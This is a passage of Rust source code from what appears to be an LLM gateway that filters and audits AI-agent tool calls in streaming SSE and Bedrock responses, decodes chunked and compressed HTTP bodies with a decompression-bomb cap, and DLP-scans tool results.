            "outcome" => if d.allowed { "allowed" } else { "blocked" },
        )
        .increment(1);
    }
}

// reason: streaming-side counterpart to filter_non_streaming_body — same identity
// + wire fields, same per-call call sites in the cloud gateway and the endpoint
// shield-proxy. Bundling into a struct doesn't simplify the caller.
#[allow(clippy::too_many_arguments)]
pub async fn filter_sse_stream<C, R, W>(
    upstream: &mut R,
    client: &mut W,
    provider: LlmProvider,
    agent_id: &str,
    session_id: &str,
    tenant_id: &str,
    declared_tools: &[String],
    trust_level: &str,
    ctx: &C,
    host: &str,
    is_chunked: bool,
    output_chunked: bool,
    cedar_check: Option<agentum_llm_filter::StreamingCedarCheck>,
    // HITL-GAP-02: optional "was-filtered/was-rewritten" out-param. When
    // `Some`, the filter sets the bool to `true` if it rewrites/strips/filters
    // any chunk during the stream (tool_use stripped to text, or a
    // Cedar/HITL deny). Callers that need to report the audit
    // outcome of a streamed completion (the PDP R22 proxy) pass `Some` and read
    // the flag after the stream completes; all other callers pass `None`, which
    // preserves the prior behaviour exactly (the flag is never written).
    was_filtered: Option<std::sync::Arc<std::sync::atomic::AtomicBool>>,
    // eP1d: optional masked `tool_sequence` out-param for the governed-turn
    // behavior dataset. When `Some`, the filter — AFTER the stream completes —
    // builds the ordered, DLP-masked tool-call sequence from `tracker.completed`
    // (the SAME decisions that drive the audit emits above) via
    // [`build_tool_sequence`] and stores it in the slot. Callers that want
    // behavior analytics (the PDP R22 proxy, gated on `behavior_analytics`)
    // pass `Some` and read the slot after the stream completes; all other
    // callers pass `None`, preserving prior behaviour exactly (the slot is
    // never written, and no masking work runs).
    #[allow(clippy::type_complexity)] tool_sequence_out: Option<
        std::sync::Arc<std::sync::Mutex<Option<serde_json::Value>>>,
    >,
    // eP1e: optional masked `response_messages` out-param for the governed-turn
    // behavior dataset. When `Some`, the filter — AFTER the stream completes —
    // masks the assistant response text accumulated in `tracker.response_text_buf`
    // (a COPY of every TEXT delta forwarded verbatim during the stream; the
    // passthrough bytes are NEVER altered) via [`build_response_messages`] and
    // stores the resulting `[{role:"assistant", content:<masked>, pii_kinds}]`
    // JSON in the slot. The response carries heightened PII (the model may echo
    // prompt PII), so masking is MANDATORY and happens here in the masking home.
    // Callers that want behavior analytics (the PDP R22 proxy, gated on
    // `behavior_analytics`) pass `Some` and read the slot after the stream
    // completes; all other callers pass `None`, preserving prior behaviour
    // exactly (the slot is never written, and no masking work runs).
    #[allow(clippy::type_complexity)] response_text_out: Option<
        std::sync::Arc<std::sync::Mutex<Option<serde_json::Value>>>,
    >,
    // eP1f: optional streaming token-usage out-param for the governed-turn
    // behavior dataset. When `Some`, the filter — AFTER the stream completes —
    // reads the `(prompt_tokens, completion_tokens)` the tracker accumulated
    // observe-only from the provider's usage-bearing events
    // (`tracker.usage_prompt_tokens` / `usage_completion_tokens`) and, when BOTH
    // are present, stores the pair in the slot. Token counts are integers (not
    // PII) so no DLP masking applies — mirroring the non-streaming eP1f path.
    // Callers that want behavior analytics (the PDP R22 proxy, gated on
    // `behavior_analytics`) pass `Some` and read the slot after the stream
    // completes; all other callers pass `None`, preserving prior behaviour
    // exactly (the slot is never written; absent usage never fabricates counts).
    usage_out: Option<StreamingUsageSlot>,
) -> Result<(), std::io::Error>
where
    C: MitmContext,
    R: tokio::io::AsyncRead + Unpin,
    W: tokio::io::AsyncWrite + Unpin,
{
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let eval_ctx = EvalContext {
        agent_id,
        session_id,
        tenant_id,
        declared_tools,
        trust_level,
        // GOVERNED-CAPABILITY-LIFECYCLE Phase A.2: read the agent's posture from
        // the deployment-specific MitmContext. The trait default is
        // `Inherit` (the EXACT legacy fence: empty declared = unconstrained,
        // non-empty blocks undeclared) so every impl that has NOT wired a real
        // posture — cloud gateway, shield-proxy endpoint, MCP adapter, the
        // capturing test ctxs — is byte-for-byte unchanged. Only the R22
        // `PdpMitmContext`, which sources the posture from the bundle's
        // `governance_posture`, returns `Observe` / `Enforce` here.
        posture: ctx.governance_posture(),
    };

    let mode = ctx.gateway_mode();
    // GOVERNED-CAPABILITY-LIFECYCLE Phase A.3 (GAP 1): the per-agent posture is
    // authoritative over the global mode on the strip path. `Enforce` posture
    // always strips, `Observe` never strips (learning mode), `Inherit`/NULL
    // follows the global mode (byte-for-byte legacy).
    let enforce = effective_enforce(ctx.governance_posture(), mode);
    tracing::debug!(
        host,
        is_chunked,
        output_chunked,
        ?mode,
        cedar = cedar_check.is_some(),
        "filter_sse_stream: entry"
    );
    let mut parser = agentum_llm_filter::SseParser::new();
    // Streaming-Cedar gap closure: when the gateway supplies a
    // `cedar_check` closure, the tracker runs Gate 2 after declared_tools.
    // Without this, the streaming SSE filter only enforced Gate 1 — Cedar
    // `forbid(action == tool:X)` rules silently never fired for streaming
    // chat completions (the LibreChat default). An argument rule is a Cedar
    // rule the closure evaluates (R23 §8.1: there is no Gate 3).
    let mut tracker = agentum_llm_filter::StreamingToolCallTracker::new(provider);
    if let Some(check) = cedar_check {
        tracker = tracker.with_cedar_check(check);
    }
    // R01 §5: the decision audit is emitted by this guard — at stream end on
    // the normal path, and from `Drop` on EVERY other exit (client disconnect
    // surfacing as a write error, upstream read error, or the whole future
    // being dropped mid-stream), so a tool call decided before the client
    // went away is never lost from the audit.
    let mut guard = StreamAuditGuard {
        ctx,
        provider,
        mode,
        agent_id,
        session_id,
        tenant_id,
        host,
        tracker,
        emitted: false,
    };
    let mut read_buf = vec![0u8; 8192];
    // Track last 5 bytes across reads to detect the HTTP/1.1 chunked
    // terminal "0\r\n\r\n". Keep-alive upstream connections never send
    // TCP EOF after the final chunk — without this we block forever.
    let mut tail_buf = [0u8; 5];
    let mut tail_len: usize = 0;
    // Chunked-encoding decode state for enforce mode. In passthrough mode
    // we forward upstream bytes verbatim (chunk headers intact). In
    // enforce mode we must strip chunk-size lines before feeding to the
    // SseParser; otherwise "a3\r\n" prefixes land inside SSE event text,
    // garbling tool-name JSON and causing ZlibError on the client side.
    // Only used when `is_chunked` — non-chunked SSE responses (Content-Length)
    // have no framing to strip.
    let mut chunk_dec = ChunkedDecoder::new();

    // Output writer helper — picks between chunked-encoded or raw-bytes
    // emission based on the `output_chunked` flag. The two production
    // call sites (gateway H1.1 + gateway H2 → H1.1 translator) emit a
    // `Transfer-Encoding: chunked` response header to the client and so
    // pass `output_chunked=true`; the endpoint shield-proxy mirrors the
    // upstream's framing on the client; tests of this function pass
    // `false` to inspect the raw SSE wire shape.
    async fn emit<W: tokio::io::AsyncWrite + Unpin>(
        writer: &mut W,
        data: &[u8],
        output_chunked: bool,
    ) -> Result<(), std::io::Error> {
        use tokio::io::AsyncWriteExt;
        if output_chunked {
            write_chunk(writer, data).await
        } else {
            writer.write_all(data).await
        }
    }

    loop {
        let n = upstream.read(&mut read_buf).await?;
        if n == 0 {
            let flush_bytes = guard.tracker.flush(&eval_ctx);
            if enforce {
                if !flush_bytes.is_empty() {
                    emit(client, &flush_bytes, output_chunked).await?;
                }
                // Terminal chunk — signals end of body to the HTTP/1.1 client.
                if output_chunked {
                    client.write_all(b"0\r\n\r\n").await?;
                }
            }
            break;
        }

        // Update 5-byte trailing window (operates on raw bytes, both modes).
        let raw = &read_buf[..n];
        if raw.len() >= 5 {
            tail_buf.copy_from_slice(&raw[raw.len() - 5..]);
            tail_len = 5;
        } else {
            let shift = (tail_len + raw.len()).saturating_sub(5);
            tail_buf.copy_within(shift..tail_len, 0);
            tail_len = tail_len.saturating_sub(shift);
            tail_buf[tail_len..tail_len + raw.len()].copy_from_slice(raw);
            tail_len += raw.len();
        }

        if enforce {
            // Decode chunked framing if needed, then parse SSE events.
            // Re-encode filtered events as new chunks for the client.
            let plain: std::borrow::Cow<[u8]> = if is_chunked {
                chunk_dec.feed(raw).into()
            } else {
                raw.into()
            };
            if !plain.is_empty() {
                let events = parser.feed(&plain);
                for (event, raw_bytes) in &events {
                    let output = guard.tracker.feed_event(event, raw_bytes, &eval_ctx);
                    if !output.is_empty() {
                        emit(client, &output, output_chunked).await?;
                    }
                }
            }
        } else {
            // Passthrough: forward the original chunked bytes verbatim.
            client.write_all(raw).await?;
            // Still run the parser/tracker for audit purposes (no blocking).
            let events = parser.feed(raw);
            for (event, raw_bytes) in &events {
                let _ = guard.tracker.feed_event(event, raw_bytes, &eval_ctx);
            }
        }

        // Chunked-transfer terminal "0\r\n\r\n": the server won't close
        // TCP on a keep-alive connection, so we must detect this boundary.
        if tail_len == 5 && &tail_buf[..] == b"0\r\n\r\n" {
            let flush_bytes = guard.tracker.flush(&eval_ctx);
            if enforce {
                if !flush_bytes.is_empty() {
                    emit(client, &flush_bytes, output_chunked).await?;
                }
                // Terminal chunk — signals end of body to the HTTP/1.1 client.
                if output_chunked {
                    client.write_all(b"0\r\n\r\n").await?;
                }
            }
            // In passthrough mode the upstream's own "0\r\n\r\n" bytes were
            // already forwarded verbatim by the write_all above.
            break;
        }
    }

    // Emit the decision audit (ToolCallObserved + DecisionEmitted per
    // completed tool call) — see `emit_stream_audit`.
    // The guard's `Drop` runs the same emission on every early exit above.
    guard.emit_now();

    // HITL-GAP-02: surface whether this stream was filtered/rewritten so the
    // caller can stamp the correct audit outcome (instead of hardcoding "ok").
    // The tracker owns the rewrite signal — OR together every way it can edit
    // the stream: a tool_use block stripped to text (`rewrote_tool_use_to_text`)
    // or a completed tool call denied by Gate-1/2 (`completed` with
    // `!allowed`). `None` callers skip this entirely, preserving the prior
    // behaviour byte-for-byte.
    if let Some(flag) = was_filtered {
        let filtered = guard.tracker.rewrote_tool_use_to_text
            || guard.tracker.completed.iter().any(|d| !d.allowed);
        if filtered {
            flag.store(true, std::sync::atomic::Ordering::Relaxed);
        }
    }

    // eP1d: when the caller wants the behavior dataset, build the masked
    // `tool_sequence` from the SAME completed decisions the audit emits above
    // used (`tracker.completed`). Args are DLP-masked inside `build_tool_sequence`
    // so raw tool arguments never leave this crate. Only runs when the slot is
    // `Some` (gated upstream on `behavior_analytics`); `None` is byte-for-byte today.
    if let Some(slot) = tool_sequence_out {
        let seq = build_tool_sequence(
            ctx.dlp_scope(),
            guard.tracker.completed.iter().map(|d| {
                (
                    d.tool_call.id.as_str(),
                    d.tool_call.name.as_str(),
                    d.tool_call.arguments.as_str(),
                    d.allowed,
                    d.would_block,
                    d.reason.as_deref(),
                )
            }),
        );
        if let Ok(mut guard) = slot.lock() {
            *guard = Some(seq);
        }
    }

    // eP1e: when the caller wants the behavior dataset, mask the assistant
    // response text the tracker accumulated during the stream
    // (`tracker.response_text_buf` — a COPY of the TEXT deltas; the forwarded
    // bytes were never altered) into the `response_messages` JSON. Masking +
    // the 8 KiB cap happen inside `build_response_messages` so raw model output
    // never leaves this crate. Only runs when the slot is `Some` (gated upstream
    // on `behavior_analytics`); `None` is byte-for-byte today.
    if let Some(slot) = response_text_out {
        if let Some(msgs) = build_response_messages(&guard.tracker.response_text_buf) {
            if let Ok(mut guard) = slot.lock() {
                *guard = Some(msgs);
            }
        }
    }

    // eP1f: when the caller wants streaming usage, read the token counts the
    // tracker accumulated observe-only during the stream. Only stores when BOTH
    // counts are present (mirrors the non-streaming `parse_usage` contract — a
    // partial/aborted stream leaves usage NULL rather than shipping a half
    // count). Token counts are not PII, so no masking step is needed. Only runs
    // when the slot is `Some` (gated upstream on `behavior_analytics`); `None`
    // is byte-for-byte today.
    if let Some(slot) = usage_out {
        if let (Some(pt), Some(ct)) = (
            guard.tracker.usage_prompt_tokens,
            guard.tracker.usage_completion_tokens,
        ) {
            if let Ok(mut guard) = slot.lock() {
                *guard = Some((pt, ct));
            }
        }
    }

    Ok(())
}

// reason: streaming Bedrock counterpart to filter_sse_stream — same identity +
// wire fields, same per-call call sites in the cloud gateway. Bundling into a
// struct doesn't simplify the caller.
#[allow(clippy::too_many_arguments)]
/// Filter tool calls from a Bedrock Converse **streaming** response that uses
/// the AWS binary `vnd.amazon.eventstream` framing (NOT `text/event-stream`).
///
/// Bedrock's `converse-stream` never reaches [`filter_sse_stream`] because the
/// SSE parser doesn't understand the binary framing — so without this function
/// Gate-1/2/3 are bypassed for Bedrock streaming tool calls (the response just
/// pipes through verbatim). Here we decode the framing with
/// [`agentum_llm_filter::BedrockEventStreamDecoder`], drive each event through
/// the SAME [`agentum_llm_filter::StreamingToolCallTracker`] Gate-1/2/3 logic
/// the OpenAI/Anthropic SSE path uses, and:
///
/// - forward non-tool / allowed-tool frames verbatim;
/// - withhold (buffer) tool-call start/delta frames so a partial tool call we
///   may block never leaks;
/// - on a Block decision, STOP forwarding upstream frames and terminate the
///   stream (the buffered tool-call frames are dropped). No verbatim
///   pass-through of a blocked tool call.
///
/// Full in-band frame rewrite (re-encoding a `messageStop: end_turn` + a text
/// block notice) is a follow-up — see the TODO in
/// [`agentum_llm_filter::StreamingToolCallTracker::feed_bedrock_event`]. The
/// interim contract already guarantees the blocked tool call is suppressed.
///
/// Audit emission mirrors [`filter_sse_stream`]: `ToolCallObserved` +
/// per-decision `ToolCallDecisionEvent`, so dashboards joining streaming +
/// non-streaming Bedrock events see identical shapes.
pub async fn filter_bedrock_event_stream<C, R, W>(
    upstream: &mut R,
    client: &mut W,
    agent_id: &str,
    session_id: &str,
    tenant_id: &str,
    declared_tools: &[String],
    trust_level: &str,
    ctx: &C,
    host: &str,
    output_chunked: bool,
    cedar_check: Option<agentum_llm_filter::StreamingCedarCheck>,
) -> Result<(), std::io::Error>
where
    C: MitmContext,
    R: tokio::io::AsyncRead + Unpin,
    W: tokio::io::AsyncWrite + Unpin,
{
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    let provider = LlmProvider::BedrockConverse;
    let eval_ctx = EvalContext {
        agent_id,
        session_id,
        tenant_id,
        declared_tools,
        trust_level,
        // GOVERNED-CAPABILITY-LIFECYCLE Phase A.2: read the agent's posture from
        // the deployment-specific MitmContext. The trait default is
        // `Inherit` (the EXACT legacy fence: empty declared = unconstrained,
        // non-empty blocks undeclared) so every impl that has NOT wired a real
        // posture — cloud gateway, shield-proxy endpoint, MCP adapter, the
        // capturing test ctxs — is byte-for-byte unchanged. Only the R22
        // `PdpMitmContext`, which sources the posture from the bundle's
        // `governance_posture`, returns `Observe` / `Enforce` here.
        posture: ctx.governance_posture(),
    };

    let mode = ctx.gateway_mode();
    // GOVERNED-CAPABILITY-LIFECYCLE Phase A.3 (GAP 1): the per-agent posture is
    // authoritative over the global mode on the strip path. `Enforce` posture
    // always strips, `Observe` never strips (learning mode), `Inherit`/NULL
    // follows the global mode (byte-for-byte legacy).
    let enforce = effective_enforce(ctx.governance_posture(), mode);
    tracing::debug!(
        host,
        output_chunked,
        ?mode,
        cedar = cedar_check.is_some(),
        "filter_bedrock_event_stream: entry"
    );

    let mut decoder = agentum_llm_filter::BedrockEventStreamDecoder::new();
    let mut tracker = agentum_llm_filter::StreamingToolCallTracker::new(provider);
    if let Some(check) = cedar_check {
        tracker = tracker.with_cedar_check(check);
    }

    async fn emit<W: tokio::io::AsyncWrite + Unpin>(
        writer: &mut W,
        data: &[u8],
        output_chunked: bool,
    ) -> Result<(), std::io::Error> {
        use tokio::io::AsyncWriteExt;
        if output_chunked {
            write_chunk(writer, data).await
        } else {
            writer.write_all(data).await
        }
    }

    let mut read_buf = vec![0u8; 8192];
    let mut blocked = false;

    loop {
        let n = upstream.read(&mut read_buf).await?;
        if n == 0 {
            break;
        }
        let raw = &read_buf[..n];

        if !enforce {
            // Observe mode: forward verbatim, still decode to drive the
            // tracker for audit (no blocking).
            client.write_all(raw).await?;
            for event in decoder.feed(raw) {
                let frame = agentum_llm_filter::bedrock_stream::encode_message(
                    event.event_type.as_deref().unwrap_or(""),
                    &event.payload,
                );
                let _ = tracker.feed_bedrock_event(
                    event.event_type.as_deref(),
                    &event.payload,
                    &frame,
                    &eval_ctx,
                );
            }
            if decoder.framing_error {
                tracing::warn!(
                    host,
                    "Bedrock event-stream framing error (observe) — stopping decode"
                );
                // Keep forwarding raw is impossible after read loop body; just
                // copy the rest verbatim and return.
                tokio::io::copy(upstream, client).await?;
                break;
            }
            continue;
        }

        // Enforce mode: decode, gate, forward/buffer/terminate. We re-emit a
        // re-encoded frame per decoded message rather than the raw read chunk,
        // because a single read may contain whole + partial messages; the
        // decoder owns message-boundary reassembly.
        let events = decoder.feed(raw);
        if decoder.framing_error {
            // Corrupt framing — we can no longer safely gate. Fail closed:
            // stop the stream rather than pass undecodable bytes that could
            // smuggle a blocked tool call.
            tracing::warn!(
                host,
                "Bedrock event-stream framing error (enforce) — terminating stream fail-closed"
            );
            blocked = true;
            break;
        }
        for event in events {
            let frame = agentum_llm_filter::bedrock_stream::encode_message(
                event.event_type.as_deref().unwrap_or(""),
                &event.payload,
            );
            let action = tracker.feed_bedrock_event(
                event.event_type.as_deref(),
                &event.payload,
                &frame,
                &eval_ctx,
            );
            match action {
                agentum_llm_filter::BedrockStreamAction::Forward(bytes) => {
                    if !bytes.is_empty() {
                        emit(client, &bytes, output_chunked).await?;
                    }
                }
                agentum_llm_filter::BedrockStreamAction::Buffer => {
                    // Withhold — a tool call is accumulating.
                }
                agentum_llm_filter::BedrockStreamAction::Block => {
                    // A tool call was denied. Stop forwarding; the buffered
                    // tool-call frames are dropped (never emitted). Terminate.
                    blocked = true;
                    break;
                }
            }
        }
        if blocked {
            break;
        }
    }

    // Flush any pending tool calls that never saw a contentBlockStop (defensive
    // — keeps `completed` populated for audit on a truncated upstream).
    let _ = tracker.flush(&eval_ctx);

    if enforce && output_chunked {
        // Terminal chunk — signals end of body to the HTTP/1.1 client.
        client.write_all(b"0\r\n\r\n").await?;
    }

    if blocked {
        metrics::counter!(
            "agentum_llm_filter_bedrock_stream_blocked_total",
            "host" => host.to_string(),
        )
        .increment(1);
    }

    // ── Audit emission (mirrors filter_sse_stream) ──────────────────────────
    for d in &tracker.completed {
        let arg_bytes = d.tool_call.arguments.as_bytes();
        let arguments_hash = agentum_audit_endpoint::endpoint::event::hash_payload(arg_bytes);
        ctx.emit_tool_call_observed(&ToolCallObserved {
            tool_call_id: &d.tool_call.id,
            tool_name: &d.tool_call.name,
            arguments_hash,
            arguments_size_bytes: arg_bytes.len() as u32,
            provider: provider.as_str(),
            tenant_id: Some(tenant_id),
            device_id: None,
            agent_id: Some(agent_id),
            session_id: Some(session_id),
            host,
        });
    }

    for d in &tracker.completed {
        let shell_audit = d
            .shell
            .as_ref()
            .map(|e| shell_call_audit(ctx.dlp_scope(), e));
        ctx.emit_tool_call_decision(&ToolCallDecisionEvent {
            tool_call_id: &d.tool_call.id,
            tool_name: &d.tool_call.name,
            allowed: d.allowed,
            // GOVERNED-CAPABILITY-LIFECYCLE Phase A.3 (GAP 2): persist the
            // observe-mode would-deny signal on the bedrock stream path too.
            would_block: d.would_block,
            reason: d.reason.as_deref().unwrap_or(""),
            provider: provider.as_str(),
            streaming: true,
            mode,
            tenant_id: Some(tenant_id),
            device_id: None,
            agent_id: Some(agent_id),
            session_id: Some(session_id),
            host,
            // G2 — canonical MCP attribution resolved by the streaming
            // cedar_check; `None` for built-in / non-MCP tools.
            resource: d.resource.as_deref(),
            server_id: d.server_id.as_deref(),
            // Task B — every evaluated shell sub-action + redacted command.
            shell: shell_audit.as_ref(),
        });
        metrics::counter!(
            "agentum_llm_filter_tool_calls_total",
            "provider" => provider.as_str(),
            "outcome" => if d.allowed { "allowed" } else { "blocked" },
        )
        .increment(1);
    }

    Ok(())
}

/// H9: rebuild an HTTP/1.1 response head for a rewritten, fully-buffered,
/// plain (un-chunked, uncompressed) body of `body_len` bytes.
///
/// Drops every `Content-Length`, `Transfer-Encoding` and `Content-Encoding`
/// line, appends exactly one `Content-Length: body_len`, and terminates the
/// head with exactly one blank line — whatever trailing CRLFs the input had.
/// (The old `update_content_length` path appended a CRLF per split segment,
/// so a head ending in `\r\n\r\n` came out ending in `\r\n\r\n\r\n`; the
/// client then counted that stray CRLF as the first 2 body bytes and lost
/// the final `}}` of the JSON.)
///
/// Empty `headers` → `"\r\n"`: the PDP R22 proxy passes an empty head into
/// [`filter_non_streaming_body`] and strips that 2-byte sentinel.
pub fn rewrite_response_head(headers: &[u8], body_len: usize) -> Vec<u8> {
    if headers.is_empty() {
        return b"\r\n".to_vec();
    }
    let text = String::from_utf8_lossy(headers);
    let mut out = String::with_capacity(text.len() + 32);
    for line in text.split("\r\n") {
        if line.is_empty() {
            continue;
        }
        let name = line.split_once(':').map(|(n, _)| n.trim()).unwrap_or("");
        if name.eq_ignore_ascii_case("content-length")
            || name.eq_ignore_ascii_case("transfer-encoding")
            || name.eq_ignore_ascii_case("content-encoding")
        {
            continue;
        }
        out.push_str(line);
        out.push_str("\r\n");
    }
    out.push_str(&format!("Content-Length: {body_len}\r\n\r\n"));
    out.into_bytes()
}

/// Decode an HTTP/1.1 `Transfer-Encoding: chunked` body (RFC 9112 §7.1).
/// Chunk extensions and trailers are ignored. Returns `None` on malformed
/// framing or when the decoded size would exceed the decode cap.
pub fn dechunk_body(body: &[u8]) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(body.len());
    let mut pos = 0usize;
    loop {
        let rel = body.get(pos..)?.windows(2).position(|w| w == b"\r\n")?;
        let size_line = std::str::from_utf8(&body[pos..pos + rel]).ok()?;
        let size_hex = size_line.split(';').next().unwrap_or("").trim();
        let size = usize::from_str_radix(size_hex, 16).ok()?;
        pos += rel + 2;
        if size == 0 {
            return Some(out);
        }
        let end = pos.checked_add(size)?;
        if out.len() + size > MAX_DECODED_BODY {
            return None;
        }
        out.extend_from_slice(body.get(pos..end)?);
        if body.get(end..end + 2)? != b"\r\n" {
            return None;
        }
        pos = end + 2;
    }
}

/// H9: produce the plain body bytes of a buffered HTTP/1.1 response for
/// inspection — de-chunk when `Transfer-Encoding: chunked`, then undo any
/// `Content-Encoding` (see [`decode_content_encoding`]). Returns `None` when
/// the body is already plain (or cannot be decoded; the caller then
/// inspects the raw bytes, same as before).
pub fn decode_response_body(headers: &[u8], body: &[u8]) -> Option<Vec<u8>> {
    let head = std::str::from_utf8(headers).ok()?;
    let is_chunked = head.split("\r\n").any(|line| {
        line.split_once(':').is_some_and(|(n, v)| {
            n.trim().eq_ignore_ascii_case("transfer-encoding")
                && v.to_ascii_lowercase().contains("chunked")
        })
    });
    let dechunked = if is_chunked {
        Some(dechunk_body(body)?)
    } else {
        None
    };
    let plain = dechunked.as_deref().unwrap_or(body);
    match decode_content_encoding(headers, plain) {
        Some(decoded) => Some(decoded),
        None => dechunked,
    }
}

/// Update Content-Length header value in an HTTP response header string.
pub fn update_content_length(headers: &str, new_length: usize) -> String {
    let mut result = String::with_capacity(headers.len());
    for line in headers.split("\r\n") {
        if line.to_ascii_lowercase().starts_with("content-length:") {
            result.push_str(&format!("Content-Length: {new_length}"));
        } else {
            result.push_str(line);
        }
        result.push_str("\r\n");
    }
    result
}

/// Upper bound on decompressed request-body size (16 MiB).
///
/// A `Content-Encoding`-compressed body can expand catastrophically (a
/// "zip bomb": a few KiB of zstd/gzip can inflate to gigabytes). The DLP
/// scanners run a regex `Detector` over the full decoded buffer, so an
/// unbounded inflate would let a hostile client OOM the endpoint proxy.
/// We cap the decoded output: streaming decoders stop reading once they've
/// produced this many bytes, and we discard the result if the cap is hit
/// (caller falls back to scanning the raw/compressed bytes — fail-OPEN,
/// matching the unknown-encoding posture below).
const MAX_DECODED_BODY: usize = 16 * 1024 * 1024;

/// Read the `Content-Encoding` request header (case-insensitive) from the
/// raw request HEAD bytes and decompress `body` accordingly so the DLP
/// scanners see plaintext JSON.
///
/// EP-WS-FALLBACK: codex's HTTPS fallback `POST /backend-api/codex/responses`
/// ships its prompt body with `content-encoding: zstd`; the h1 DLP path's
/// `serde_json::from_slice` on the still-compressed bytes failed to parse, so
/// the prompt was forwarded ungoverned (the WS enforce bypass). Decompressing
/// here — before the scan — closes that gap; the caller still forwards the
/// ORIGINAL (compressed) bytes upstream on allow, so no re-framing is needed.
///
/// Returns:
/// - `Some(decoded)` — `body` was decompressed (`zstd` / `gzip` / `x-gzip` /
///   `deflate`), capped at [`MAX_DECODED_BODY`].
/// - `None` — `identity` / absent / unknown encoding, OR a decode error, OR the
///   decompression-bomb cap was exceeded. The caller then scans the raw bytes
///   unchanged (current behavior). Fail-OPEN, matching the Unknown-provider
///   posture elsewhere in this crate.
///
// TODO(EP-WS-FALLBACK hardening): a future pass could fail-CLOSED for
// recognized LLM hosts — a decode error / unknown encoding on a known provider
// is more likely an evasion attempt than a benign passthrough. Out of scope
// here (would require host classification at this seam + a config flag).
pub fn decode_content_encoding(req_head: &[u8], body: &[u8]) -> Option<Vec<u8>> {
    // Find the `Content-Encoding` header value (case-insensitive name) in the
    // request head. Header lines are CRLF-separated; the head may or may not
    // include the trailing blank line — splitting on "\r\n" handles both.
    let head = std::str::from_utf8(req_head).ok()?;
    let encoding = head.split("\r\n").find_map(|line| {
        let (name, value) = line.split_once(':')?;
        if name.trim().eq_ignore_ascii_case("content-encoding") {
            Some(value.trim().to_ascii_lowercase())
        } else {
            None
        }
    })?;

    // A `Content-Encoding` can technically be a comma-separated list applied in
    // order (e.g. `gzip, zstd`); the agent stacks we govern emit a single token.
    // Take the last (outermost) token — that's the encoding actually on the wire.
    let encoding = encoding
        .rsplit(',')
        .map(str::trim)
        .find(|t| !t.is_empty())
        .unwrap_or("")
        .to_string();

    /// Drain a decoder into a Vec, stopping (and signalling failure) if it
    /// would exceed [`MAX_DECODED_BODY`]. Returns `None` on any IO/decode error.
    fn read_capped<R: std::io::Read>(mut reader: R) -> Option<Vec<u8>> {
        let mut out = Vec::new();
        let mut buf = [0u8; 8192];
        loop {
            match reader.read(&mut buf) {
                Ok(0) => break,
                Ok(n) => {
                    if out.len() + n > MAX_DECODED_BODY {
                        tracing::warn!(
                            decoded_so_far = out.len(),
                            cap = MAX_DECODED_BODY,
                            "decode_content_encoding: decompressed body exceeded cap — \
                             discarding (decompression-bomb guard; falling back to raw scan)"
                        );
                        return None;
                    }
                    out.extend_from_slice(&buf[..n]);
                }
                Err(e) => {
                    tracing::warn!(error = %e, "decode_content_encoding: decode error");
                    return None;
                }
            }
        }
        Some(out)
    }

    match encoding.as_str() {
        // Absent token / explicit identity → caller scans the raw body.
        "" | "identity" => None,
        "zstd" => match zstd::stream::decode_all(body) {
            Ok(decoded) if decoded.len() <= MAX_DECODED_BODY => Some(decoded),
            Ok(_) => {
                tracing::warn!(
                    cap = MAX_DECODED_BODY,
                    "decode_content_encoding: zstd body exceeded cap — \
                     discarding (decompression-bomb guard; falling back to raw scan)"
                );
                None
            }
            Err(e) => {
                tracing::warn!(error = %e, "decode_content_encoding: zstd decode failed");
                None
            }
        },
        "gzip" | "x-gzip" => read_capped(flate2::read::GzDecoder::new(body)),
        // RFC 7230 `deflate` is ambiguous on the wire: some senders use zlib
        // framing (RFC 1950), others raw DEFLATE (RFC 1951). Try zlib first,
        // then fall back to raw.
        "deflate" => read_capped(flate2::read::ZlibDecoder::new(body))
            .or_else(|| read_capped(flate2::read::DeflateDecoder::new(body))),
        // Unknown encoding (e.g. `br`) → fail-OPEN: scan raw, log it.
        other => {
            tracing::warn!(
                encoding = other,
                "decode_content_encoding: unhandled Content-Encoding — \
                 scanning raw body (fail-open, matches Unknown-provider posture)"
            );
            None
        }
    }
}

/// Scan tool-result blocks in a client-side LLM **request** body with the
/// DLP detector.
///
/// Callers invoke this after they've already decided the request is an
/// LLM turn that carries tool results back to the model (OpenAI
/// `role: "tool"` messages, Anthropic `tool_result` content blocks).
/// Per match, one audit event is emitted via
/// [`MitmContext::emit_tool_call_decision`] with:
///
/// - `allowed = true` — this hook observes, it does not block. Blocking
///   on PII in tool results is a future policy decision; this hook only
///   counts findings.
/// - `reason` — either empty (`""`) when the DLP scan came back clean,
///   or `"dlp:<kind_1>,<kind_2>,..."` listing the distinct classifier
///   kinds that matched. Operators query on this prefix to build DLP
///   dashboards without re-parsing the arguments hash.
/// - `tool_call_id` — the OpenAI `tool_call_id` / Anthropic
///   `tool_use_id` that correlates back to the prior `ToolCallObserved`
///   event, so dashboards can join result → call.
///
/// Body hashing uses [`agentum_dlp::hash_bytes`] (blake3) — the same
/// helper used by the response-side tool-call observer so hashes stay
/// provider-agnostic and deterministic.
///
/// Best-effort: a malformed JSON body, a non-UTF-8 body, or a body
/// without any tool-result messages is a silent no-op. Never returns
/// an error — the caller's hot path must not stall on a DLP parse
/// miss.
pub fn scan_request_tool_results<C>(
    provider: LlmProvider,
    request_body: &[u8],
    ctx: &C,
    agent_id: &str,
    session_id: &str,
    tenant_id: &str,
    host: &str,
) -> DlpOutcome
where
    C: MitmContext,
{
    let body_str = match std::str::from_utf8(request_body) {
        Ok(s) => s,
        Err(_) => return DlpOutcome::Pass,
    };
    let parsed: serde_json::Value = match serde_json::from_str(body_str) {
        Ok(v) => v,
        Err(_) => return DlpOutcome::Pass,
    };

    let results = match provider {
        LlmProvider::OpenAi => agentum_dlp::extract_tool_results_openai(&parsed),
        LlmProvider::Anthropic => agentum_dlp::extract_tool_results_anthropic(&parsed),
        // Converse `toolResult` blocks use a distinct wire shape
        // (`messages[].content[].toolResult.content[]`). Now scanned via the
        // dedicated extractor (PASS2-BEDROCK-01).
        LlmProvider::BedrockConverse => agentum_dlp::extract_tool_results_bedrock_converse(&parsed),
        // InvokeModel passthrough (Titan / Llama / Nova / Mistral) is
        // model-specific and not Converse-shaped — nothing to extract.
        LlmProvider::BedrockInvokePassthrough => Vec::new(),
        // Gemini / Cohere native: no dedicated tool-result extractor yet in
        // agentum-dlp. Request prompt DLP still runs (extract_prompt_messages);
        // tool-result-specific scanning for these providers is a follow-up.
        // (PASS2-GEMINI-01)
        LlmProvider::GeminiNative | LlmProvider::CohereNative => Vec::new(),
    };

    if results.is_empty() {
        return DlpOutcome::Pass;
